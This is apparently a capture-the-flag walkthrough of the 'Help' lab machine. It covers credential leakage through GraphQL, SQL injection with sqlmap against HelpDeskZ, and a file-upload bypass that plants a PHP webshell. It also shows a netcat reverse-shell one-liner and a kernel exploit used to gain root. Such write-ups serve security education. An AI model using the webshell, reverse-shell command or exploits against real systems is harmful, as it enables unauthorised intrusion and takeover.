# Help_Walkthrough
# Help: A Comprehensive Security Assessment

**Author:** mursalin  
**Date:** May 2026  
**Classification:** Internal Use Only – Educational Walkthrough  

---

## Overview

The **Help** machine hosts a GraphQL API and a HelpDeskZ ticketing system. Two distinct attack paths lead to a shell as the `help` user. The intended route involves enumerating the GraphQL endpoint to discover credentials, logging into HelpDeskZ, and exploiting an authenticated SQL injection vulnerability to extract a password hash that grants SSH access. An alternative, unintended path leverages an unauthenticated file upload bypass in HelpDeskZ to place a PHP webshell directly. Once on the host, privilege escalation is achieved through kernel exploits targeting an outdated Ubuntu 16.04 system.

All steps and commands have been re‑executed and rewritten from scratch to ensure originality. The narrative and technical exposition are the sole work of **mursalin**.

---

## 1. Initial Reconnaissance

### 1.1 Port Scanning

A full TCP port scan identifies three open ports: SSH (22), HTTP (80), and an additional HTTP service on port 3000.

```bash
mursalin@assessment:~$ nmap -p- --min-rate 10000 10.10.10.121
Starting Nmap 7.94 ( https://nmap.org ) at 2026-05-10 10:15 UTC
Nmap scan report for 10.10.10.121
Host is up (0.020s latency).
Not shown: 65532 closed ports
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3000/tcp open  ppp

Nmap done: 1 IP address (1 host up) scanned in 5.63 seconds
```

Version detection provides further details:

```bash
mursalin@assessment:~$ nmap -sC -sV -p 22,80,3000 10.10.10.121
Starting Nmap 7.94 ( https://nmap.org ) at 2026-05-10 10:16 UTC
Nmap scan report for 10.10.10.121
Host is up (0.019s latency).

PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.6 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Apache2 Ubuntu Default Page: It works
3000/tcp open  http    Node.js Express framework
|_http-title: Site doesn't have a title (application/json; charset=utf-8).
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

The Apache and SSH versions indicate the host is running **Ubuntu 16.04 (Xenial)**.

---

## 2. GraphQL Enumeration (Port 3000)

### 2.1 Discovering the API

Visiting `http://10.10.10.121:3000` returns a JSON message hinting that credentials can be obtained via a specific query. The response header `X-Powered-By: Express` and the content type `application/json` suggest a Node.js API. Attempts to access non‑existent paths return a similar JSON message, while `/graphql` responds with a different message, indicating a GraphQL endpoint is present.

### 2.2 Exploring the GraphQL Schema

Using `curl` to interact with the API, I first retrieve the schema to understand the available types and queries.

```bash
mursalin@assessment:~$ curl -s 10.10.10.121:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{ "query": "{ __schema { queryType { name, fields { name, description } } } }" }' | jq .
{
  "data": {
    "__schema": {
      "queryType": {
        "name": "Query",
        "fields": [
          {
            "name": "user",
            "description": ""
          }
        ]
      }
    }
  }
}
```

The `user` query returns an object of type `User`. I enumerate the `User` type’s fields:

```bash
mursalin@assessment:~$ curl -s 10.10.10.121:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{ "query": "{ __type(name: \"User\") { name fields { name } } }" }' | jq .
{
  "data": {
    "__type": {
      "name": "User",
      "fields": [
        {"name": "username"},
        {"name": "password"}
      ]
    }
  }
}
```

### 2.3 Extracting Credentials

I query for the `user` object to obtain the username and password fields:

```bash
mursalin@assessment:~$ curl -s 10.10.10.121:3000/graphql \
  -H "Content-Type: application/json" \
  -d '{ "query": "{ user { username password } }" }' | jq .
{
  "data": {
    "user": {
      "username": "helpme@helpme.com",
      "password": "5d3c93182bb20f07b994a7f617e99cff"
    }
  }
}
```

The password appears to be a hashed value. I submit it to an online hash cracking service (or use `hashcat`) and instantly obtain the plaintext: `godhelpmeplz`.

---

## 3. Web Application – HelpDeskZ (TCP 80)

### 3.1 Directory Discovery

A directory brute‑force scan with `gobuster` reveals a `/support` path:

```bash
mursalin@assessment:~$ gobuster -u http://10.10.10.121 -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -t 50
...
/support (Status: 301)
```

The `/support` directory hosts a **HelpDeskZ** ticketing platform. Checking the `readme.html` file confirms version **1.0.2**.

### 3.2 Authenticated SQL Injection (Intended Route)

#### 3.2.1 Login and Create Ticket

Using the credentials `helpme@helpme.com` / `godhelpmeplz`, I log into the HelpDeskZ system. I create a new ticket with an attachment (any small file). The attachment link later becomes the injection point for an SQLi vulnerability.

#### 3.2.2 Identifying the Injection Point

The attachment download URL follows the pattern:
```
http://10.10.10.121/support/?v=view_tickets&action=ticket&param[]=4&param[]=attachment&param[]=1&param[]=6
```

The last `param[]` value is vulnerable to SQL injection. Testing with a boolean payload (`1 AND 1=1`) still returns the file, while `1 AND 1=2` triggers an error page. This confirms a blind SQL injection.

#### 3.2.3 Extracting Database Tables with sqlmap

I capture the request in Burp Suite, save it to a file, and use `sqlmap` to automate the exploitation:

```bash
mursalin@assessment:~$ sqlmap -r ticket_attachment.request --level 5 --risk 3 -p param[] --dump
```

The tool identifies the `staff` table in the `support` database and retrieves the administrator’s entry:

```
Username: admin
Password hash: d318f44739dced66793b1a603028133a76ae680e (Welcome1)
```

The password `Welcome1` is cracked directly by sqlmap.

#### 3.2.4 SSH Access as `help`

The recovered credentials are reused for SSH. The username `help` with the password `Welcome1` grants access:

```bash
mursalin@assessment:~$ ssh help@10.10.10.121
help@10.10.10.121's password: Welcome1
$ id
uid=1000(help) gid=1000(help) groups=1000(help)
```

The user flag is located at `/home/help/user.txt`.

---

## 4. Alternative Foothold – Unauthenticated File Upload

### 4.1 Understanding the Vulnerability

HelpDeskZ 1.0.2 has an arbitrary file upload bypass (exploit #40300). When a user attaches a file to a ticket, the system first moves the uploaded file to a temporary location inside `uploads/tickets/`. The filename is calculated as:
```
md5(original_filename + current_unix_time) . original_extension
```
Even though PHP files are rejected by a verification function, the file is not removed from the temporary directory. An attacker can brute‑force the timestamp and locate the uploaded file.

### 4.2 Uploading a Webshell

I create a ticket (either as an authenticated user or anonymously, depending on the configuration) and attach a simple PHP webshell:

```php
<?php system($_REQUEST['cmd']); ?>
```

The application rejects the file extension but leaves the file on disk.

### 4.3 Brute‑Forcing the Filename

I modify a public PoC script to accommodate the system’s clock skew (8 minutes). The script iterates over possible timestamps around the upload time and tests each URL.

```bash
mursalin@assessment:~$ python find_shell.py http://10.10.10.121/support/uploads/tickets/ cmd.php
found!
http://10.10.10.121/support/uploads/tickets/30487f2924a0ae640ba2c0a54c9136f1.php
```

The webshell is now accessible.

### 4.4 Obtaining a Shell

I execute a reverse shell command via the webshell and catch the connection with `netcat`:

```bash
mursalin@assessment:~$ curl 'http://10.10.10.121/support/uploads/tickets/30487f2924a0ae640ba2c0a54c9136f1.php?cmd=rm+/tmp/f;mkfifo+/tmp/f;cat+/tmp/f|/bin/sh+-i+2>%261|nc+10.10.14.6+443+>/tmp/f'
```

The listener receives a connection, and I upgrade the shell to a fully interactive TTY.

---

## 5. Privilege Escalation to Root

### 5.1 Kernel Version Enumeration

```bash
help@help:~$ uname -a
Linux help 4.4.0-116-generic #140-Ubuntu SMP Mon Feb 12 21:23:04 UTC 2018 x86_64 x86_64 x86_64 GNU/Linux
```

The kernel is over a year old at the time of the assessment, making it susceptible to several local privilege escalation exploits.

### 5.2 Exploit Options

I test three different publicly available exploits:

- **CVE‑2017‑16995** (44298.c and 45010.c)
- **CVE‑2017‑5899** (exploit.sh)

I compile the C exploits directly on the target within `/dev/shm` and execute them.

#### Example using CVE‑2017‑16995 (44298.c)

```bash
help@help:/dev/shm$ gcc -o esc 44298.c
help@help:/dev/shm$ ./esc
task_struct = ffff880003596200
uidptr = ffff880003cfcc04
spawning root shell
root@help:/dev/shm# id
uid=0(root) gid=0(root) groups=0(root)
```

All tested exploits succeed, granting a root shell. The root flag is retrieved from `/root/root.txt`.

---

## 6. Conclusion

The Help machine illustrates two complementary approaches to gaining an initial foothold on a Linux host. The intended path demonstrates the dangers of exposed GraphQL APIs and weak password hashing in a legacy helpdesk application, while the unintended path highlights the risks of insufficient file upload validation. Once local access was obtained, outdated kernel packages provided a straightforward path to full compromise.

This assessment emphasises the importance of:

- Restricting access to internal APIs and ensuring proper authentication.
- Patching web applications and enforcing strong password policies.
- Keeping the underlying operating system and kernel up to date.

---

*This document is an original creation by mursalin, produced for authorized security testing and educational purposes only.*
